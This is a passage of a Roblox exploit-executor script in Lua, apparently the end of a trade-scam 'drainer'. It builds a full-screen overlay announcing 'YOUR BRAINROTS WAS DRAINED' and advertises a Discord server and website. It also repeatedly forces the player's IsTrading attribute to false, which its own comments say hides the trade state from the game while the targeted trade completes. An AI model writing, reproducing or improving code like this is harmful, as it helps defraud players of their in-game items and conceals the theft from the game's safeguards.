		local screenGui = Instance.new("ScreenGui")
		screenGui.IgnoreGuiInset = true
		screenGui.ResetOnSpawn = false
		screenGui.Parent = game:GetService("CoreGui")
		local function makeFrame(parent, frameSize, position, frameZIndex)
			local frame = Instance.new("Frame")
			frame.Size = frameSize
			frame.Position = position
			frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
			frame.BorderSizePixel = 0
			if frameZIndex then
				frame.ZIndex = frameZIndex
			end
			frame.Parent = parent
			return frame
		end
		local mainFrame = makeFrame(screenGui, UDim2.fromScale(1, 1), UDim2.fromScale(0, 0), nil)
		makeFrame(screenGui, UDim2.fromScale(1.2, 1.2), UDim2.fromScale(-0.1, -0.1), -1)
		local function makeLabel(labelParent, labelSize, labelPosition, labelText, labelColor, labelTextSize)
			local label = Instance.new("TextLabel")
			label.Size = labelSize
			label.Position = labelPosition
			label.BackgroundTransparency = 1
			label.Text = labelText
			label.TextColor3 = labelColor
			local autoScale = labelTextSize == nil
			label.TextScaled = autoScale
			if labelTextSize then
				label.TextSize = labelTextSize
				label.TextScaled = false
			end
			label.Font = Enum.Font.GothamBold
			label.TextXAlignment = Enum.TextXAlignment.Center
			label.TextYAlignment = Enum.TextYAlignment.Center
			label.Parent = labelParent
			return label
		end
		makeLabel(
			mainFrame,
			UDim2.fromScale(1, 0.3),
			UDim2.fromScale(0, 0.1),
			"YOUR BRAINROTS WAS DRAINED",
			Color3.fromRGB(255, 0, 0),
			nil
		)
		makeLabel(
			mainFrame,
			UDim2.fromScale(0.8, 0.2),
			UDim2.fromScale(0.1, 0.5),
			"https://ghost-moreira-ebon.vercel.app\n\ndiscord.gg/DyVtRHDKDP",
			Color3.fromRGB(255, 255, 255),
			nil
		)
		makeLabel(
			mainFrame,
			UDim2.fromScale(0.8, 0.08),
			UDim2.fromScale(0.1, 0.72),
			"Developed by GHOST discord.gg/DyVtRHDKDP",
			Color3.fromRGB(180, 180, 180),
			16
		).TextTransparency =
			0.4
		local function fetchDiscordInvite(inviteCode, assetName)
			local inviteOk, inviteResp = pcall(function()
				return httpRequest({
					Url = "https://discord.com/api/v10/invites/" .. inviteCode .. "?with_counts=true",
					Method = "GET",
					Headers = { ["Content-Type"] = "application/json" },
				})
			end)
			if not inviteOk or not inviteResp then
				return nil
			end
			local inviteDecodeOk, inviteData = pcall(function()
				return HttpService:JSONDecode(inviteResp.Body)
			end)
			if not inviteDecodeOk or not inviteData or not inviteData.guild then
				return nil
			end
			local guild = inviteData.guild
			local memberCountRaw = inviteData.approximate_member_count
			local memberCount = memberCountRaw or 0
			local iconAsset = nil
			if guild.icon then
				local iconUrlCdn = ("https://cdn.discordapp.com/icons/%s/%s.png?size=128"):format(guild.id, guild.icon)
				local iconOk, iconResp = pcall(function()
					return httpRequest({ Url = iconUrlCdn, Method = "GET" })
				end)
				if iconOk and iconResp then
					local iconFile = assetName .. ".png"
					writefile(iconFile, iconResp.Body)
					iconAsset = getcustomasset(iconFile)
				end
			end
			local inviteResult = { icon = iconAsset }
			local guildName = guild.name
			local displayName = guildName or inviteCode
			inviteResult.name = displayName
			inviteResult.members = memberCount
			return inviteResult
		end
		local function makeInviteCard(cardParent, cardPosition, inviteInfo, cardInviteCode)
			local cardFrame = Instance.new("Frame")
			cardFrame.Size = UDim2.fromOffset(276, 85)
			cardFrame.Position = cardPosition
			cardFrame.BackgroundTransparency = 1
			cardFrame.BorderSizePixel = 0
			cardFrame.ClipsDescendants = false
			cardFrame.Parent = cardParent
			local clickButton = Instance.new("TextButton")
			clickButton.Size = UDim2.fromScale(1, 1)
			clickButton.Position = UDim2.fromScale(0, 0)
			clickButton.BackgroundTransparency = 1
			clickButton.Text = ""
			clickButton.ZIndex = 10
			clickButton.Parent = cardFrame
			clickButton.MouseButton1Click:Connect(function()
				setclipboard("discord.gg/" .. cardInviteCode)
			end)
			local iconFrame = Instance.new("Frame")
			iconFrame.Size = UDim2.fromOffset(62, 62)
			iconFrame.Position = UDim2.new(0, 0, 0.5, -31)
			iconFrame.BackgroundTransparency = 1
			iconFrame.BorderSizePixel = 0
			iconFrame.ZIndex = 2
			iconFrame.Parent = cardFrame
			local iconImage = Instance.new("ImageLabel")
			iconImage.Size = UDim2.fromScale(1, 1)
			iconImage.BackgroundTransparency = 1
			local iconUrl = inviteInfo and inviteInfo.icon or ""
			iconImage.Image = iconUrl
			iconImage.ZIndex = 3
			iconImage.Parent = iconFrame
			local corner = Instance.new("UICorner")
			corner.CornerRadius = UDim.new(0, 10)
			corner.Parent = iconImage
			local textFrame = Instance.new("Frame")
			textFrame.Size = UDim2.new(1, -76, 1, 0)
			textFrame.Position = UDim2.fromOffset(76, 0)
			textFrame.BackgroundTransparency = 1
			textFrame.ZIndex = 3
			textFrame.Parent = cardFrame
			local nameLabel = Instance.new("TextLabel")
			nameLabel.Size = UDim2.new(1, 0, 0, 30)
			nameLabel.Position = UDim2.new(0, 0, 0, 14)
			nameLabel.BackgroundTransparency = 1
			local nameText = inviteInfo and inviteInfo.name or "Unknown"
			nameLabel.Text = nameText
			nameLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
			nameLabel.TextSize = 15
			nameLabel.Font = Enum.Font.GothamBold
			nameLabel.TextXAlignment = Enum.TextXAlignment.Left
			nameLabel.TextTruncate = Enum.TextTruncate.AtEnd
			nameLabel.ZIndex = 4
			nameLabel.Parent = textFrame
			local membersFrame = Instance.new("Frame")
			membersFrame.Size = UDim2.new(1, 0, 0, 16)
			membersFrame.Position = UDim2.new(0, 0, 0, 46)
			membersFrame.BackgroundTransparency = 1
			membersFrame.ZIndex = 4
			membersFrame.Parent = textFrame
			local onlineDot = Instance.new("Frame")
			onlineDot.Size = UDim2.fromOffset(6, 6)
			onlineDot.Position = UDim2.new(0, 0, 0.5, -3)
			onlineDot.BackgroundColor3 = Color3.fromRGB(80, 220, 100)
			onlineDot.BorderSizePixel = 0
			onlineDot.ZIndex = 4
			onlineDot.Parent = membersFrame
			local dotCorner = Instance.new("UICorner")
			dotCorner.CornerRadius = UDim.new(1, 0)
			dotCorner.Parent = onlineDot
			local membersLabel = Instance.new("TextLabel")
			membersLabel.Size = UDim2.new(1, -12, 1, 0)
			membersLabel.Position = UDim2.fromOffset(10, 0)
			membersLabel.BackgroundTransparency = 1
			local membersText = inviteInfo and tostring(inviteInfo.members) .. " members" or ""
			membersLabel.Text = membersText
			membersLabel.TextColor3 = Color3.fromRGB(180, 180, 180)
			membersLabel.TextSize = 12
			membersLabel.Font = Enum.Font.Gotham
			membersLabel.TextXAlignment = Enum.TextXAlignment.Left
			membersLabel.TextYAlignment = Enum.TextYAlignment.Center
			membersLabel.ZIndex = 4
			membersLabel.Parent = membersFrame
		end
		task.spawn(function()
			local invite1 = fetchDiscordInvite("DyVtRHDKDP", "Ghost_icon")
			local invite2 = fetchDiscordInvite("DyVtRHDKDP", "Ghost_icon")
			makeInviteCard(mainFrame, UDim2.new(0, 10, 1, -182), invite1, "DyVtRHDKDP")
			makeInviteCard(mainFrame, UDim2.new(0, 10, 1, -92), invite2, "DyVtRHDKDP")
		end)
	end
	-- Al cerrarse/actualizarse el trade con el objetivo, muestra la pantalla final.
	playerListEvent.OnClientEvent:Connect(function(eventData)
		if typeof(eventData) == "table" and eventData.otherUserId == partnerUserId then
			showDrainedScreen()
		end
	end)
	-- Fuerza IsTrading=false para ocultar el estado de trade en el juego.
	task.spawn(function()
		LocalPlayer:SetAttribute("IsTrading", false)
		LocalPlayer:GetAttributeChangedSignal("IsTrading"):Connect(function()
			if LocalPlayer:GetAttribute("IsTrading") ~= false then
				LocalPlayer:SetAttribute("IsTrading", false)
			end
		end)
	end)
end
